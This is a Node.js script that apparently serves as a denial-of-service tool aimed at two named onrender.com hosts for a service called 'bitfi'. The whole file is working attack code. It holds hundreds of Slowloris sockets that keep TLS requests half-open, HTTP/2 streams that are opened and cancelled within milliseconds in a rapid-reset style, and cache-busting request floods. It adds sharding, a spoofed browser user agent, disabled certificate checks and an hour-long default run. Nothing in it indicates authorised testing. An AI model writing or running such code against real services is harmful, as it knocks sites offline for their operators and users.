import fs from 'node:fs';
import tls from 'node:tls';
import http2 from 'node:http2';
import https from 'node:https';

const HOSTS = ['bitfi-api.onrender.com', 'bitfi-web.onrender.com'];
const args = process.argv.slice(2);
let SHARD = 0;
for (let i = 0; i < args.length; i++) if (args[i] === '--shard') SHARD = parseInt(args[++i] || '0', 10) || 0;
const DURATION_MS = Number(process.env.DURATION_MS || 3600000);
const SLOW_PER_SHARD = Number(process.env.SLOW_SOCKETS || 300);
const H2_SESSIONS = Number(process.env.H2_SESSIONS || 40);
const RUN_ID = process.env.RUN_ID || 'bifi-manual';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const rnd = () => Math.floor(Math.random() * 1e9).toString(36);
const t0 = Date.now();
let stop = false;
const st = {
  slow_open: 0, slow_total: 0, slow_errors: 0, slow_resets: 0,
  h2_sessions: 0, h2_streams: 0, h2_errors: 0, h2_resets: 0,
  warm_requests: 0, warm_errors: 0, warm_sockets: 0, statuses: {}, lat: [],
};
function pct(arr, q) { if (!arr.length) return 0; const s = [...arr].sort((a, b) => a - b); return s[Math.min(s.length - 1, Math.floor(s.length * q))]; }

function slowloris(host, idx) {
  let sock = null, timer = null, closed = false, opened = 0;
  function cleanup() {
    if (timer) { clearInterval(timer); timer = null; }
    if (sock) {
      const s = sock; sock = null;
      try { s.destroy(); } catch {}
      st.slow_open = Math.max(0, st.slow_open - 1);
    }
  }
  function connect() {
    if (stop || closed) return;
    const t = tls.connect({ host, port: 443, servername: host, rejectUnauthorized: false });
    sock = t;
    t.setKeepAlive(true, 15000);
    t.on('secureConnect', () => {
      st.slow_open++; st.slow_total++; opened++;
      const path = host.startsWith('bitfi-api') ? `/health?cb=${rnd()}` : `/login?cb=${rnd()}`;
      const partial = `GET ${path} HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: ${UA}\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: keep-alive\r\nX-Slow-${idx}: ${'A'.repeat(180)}\r\n`;
      try { t.write(partial); } catch { st.slow_errors++; }
      timer = setInterval(() => {
        if (!t || t.destroyed) return;
        try { t.write(`X-Keep-${idx}: ${rnd()}\r\n`); } catch { st.slow_errors++; }
      }, 20000);
    });
    t.on('data', () => {});
    t.on('error', () => { st.slow_errors++; });
    t.on('close', () => {
      const wasSock = sock === t;
      if (timer) { clearInterval(timer); timer = null; }
      if (wasSock) { sock = null; st.slow_open = Math.max(0, st.slow_open - 1); }
      if (!stop && !closed) setTimeout(connect, 50 + Math.random() * 100);
    });
  }
  connect();
  return () => { closed = true; cleanup(); };
}

function h2Worker(host) {
  let session = null, closed = false;
  function connect() {
    if (stop || closed) return;
    try {
      session = http2.connect('https://' + host, { rejectUnauthorized: false });
      st.h2_sessions++;
      session.on('error', () => { st.h2_errors++; });
      session.on('close', () => {
        st.h2_sessions = Math.max(0, st.h2_sessions - 1);
        session = null;
        if (!stop && !closed) setTimeout(connect, 200);
      });
      session.on('goaway', () => { st.h2_resets++; });
    } catch { st.h2_errors++; if (!stop && !closed) setTimeout(connect, 500); }
  }
  connect();
  for (let w = 0; w < 8; w++) (async () => {
    while (!stop && !closed) {
      if (!session || session.destroyed) { await new Promise((r) => setTimeout(r, 100)); continue; }
      await new Promise((resolve) => {
        try {
          const path = host.startsWith('bitfi-api') ? `/health?cb=${rnd()}` : `/?cb=${rnd()}`;
          const stream = session.request({ ':method': 'GET', ':path': path, 'user-agent': UA, accept: '*/*' });
          st.h2_streams++;
          let done = false;
          const fin = () => { if (done) return; done = true; resolve(); };
          stream.on('response', (h) => { const s = Number(h[':status'] || 0); st.statuses[s] = (st.statuses[s] || 0) + 1; });
          stream.on('data', () => {});
          stream.on('end', fin);
          stream.on('close', fin);
          stream.on('error', () => { st.h2_errors++; fin(); });
          stream.end();
          setTimeout(() => { try { if (!stream.destroyed) { st.h2_resets++; stream.close(http2.constants.NGHTTP2_CANCEL); } } catch {} fin(); }, 150 + Math.random() * 250);
        } catch { st.h2_errors++; resolve(); }
      });
    }
  })();
  return () => { closed = true; try { session?.close(); } catch {} };
}

async function warmWorker() {
  const agent = new https.Agent({ keepAlive: true, maxSockets: 40, rejectUnauthorized: false });
  const endpoints = ['https://bitfi-api.onrender.com/health?cb=', 'https://bitfi-web.onrender.com/?cb=', 'https://bitfi-web.onrender.com/login?cb='];
  while (!stop) {
    const base = endpoints[Math.floor(Math.random() * endpoints.length)];
    const url = base + rnd();
    await new Promise((resolve) => {
      const s0 = performance.now();
      const req = https.get(url, { agent, headers: { 'user-agent': UA, accept: '*/*', 'cache-control': 'no-cache' } }, (res) => {
        st.warm_requests++;
        st.statuses[res.statusCode] = (st.statuses[res.statusCode] || 0) + 1;
        res.once('data', () => { setTimeout(() => { res.resume(); res.on('end', () => { st.lat.push(Math.round(performance.now() - s0)); if (st.lat.length > 4000) st.lat.splice(0, 1000); resolve(); }); }, 150); });
        res.on('error', () => { st.warm_errors++; resolve(); });
      });
      req.setTimeout(10000, () => { req.destroy(); st.warm_errors++; resolve(); });
      req.on('error', () => { st.warm_errors++; resolve(); });
      st.warm_sockets = agent.sockets ? Object.values(agent.sockets).reduce((a, b) => a + b.length, 0) : 0;
    });
  }
  agent.destroy();
}

console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'start', run_id: RUN_ID, agent: 'yushi', shard: SHARD, slow_sockets: SLOW_PER_SHARD, h2_sessions: H2_SESSIONS, duration_ms: DURATION_MS }));
const closers = [];
for (let i = 0; i < SLOW_PER_SHARD; i++) closers.push(slowloris(HOSTS[i % HOSTS.length], SHARD * 1000 + i));
for (let i = 0; i < H2_SESSIONS; i++) closers.push(h2Worker(HOSTS[i % HOSTS.length]));
const warmPromises = [warmWorker(), warmWorker(), warmWorker(), warmWorker()];
const iv = setInterval(() => {
  const secs = Math.max(1, (Date.now() - t0) / 1000);
  console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'progress', shard: SHARD, sec: Math.round(secs), slow_open: st.slow_open, slow_total: st.slow_total, slow_errors: st.slow_errors, h2_sessions: st.h2_sessions, h2_streams: st.h2_streams, h2_errors: st.h2_errors, h2_resets: st.h2_resets, warm_requests: st.warm_requests, warm_sockets: st.warm_sockets, statuses: st.statuses }));
}, 15000);
setTimeout(() => { stop = true; }, DURATION_MS);
while (!stop) await new Promise((r) => setTimeout(r, 1000));
clearInterval(iv);
for (const c of closers) { try { c(); } catch {} }
await Promise.race([Promise.allSettled(warmPromises), new Promise((r) => setTimeout(r, 3000))]);
const secs = Math.max(1, (Date.now() - t0) / 1000);
const result = {
  run_id: RUN_ID, agent: 'yushi', shard: SHARD, started_at: new Date(t0).toISOString(), ended_at: new Date().toISOString(),
  duration_sec: Math.round(secs), slow_open_peak: st.slow_open, slow_total: st.slow_total, slow_errors: st.slow_errors,
  h2_sessions_peak: st.h2_sessions, h2_streams: st.h2_streams, h2_errors: st.h2_errors, h2_resets: st.h2_resets,
  warm_requests: st.warm_requests, warm_errors: st.warm_errors, warm_sockets: st.warm_sockets,
  statuses: st.statuses, p50: pct(st.lat, 0.5), p95: pct(st.lat, 0.95), slow_sockets_configured: SLOW_PER_SHARD, h2_sessions_configured: H2_SESSIONS,
};
fs.writeFileSync('result.json', JSON.stringify(result, null, 2));
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'final', ...result }));
process.exit(0);
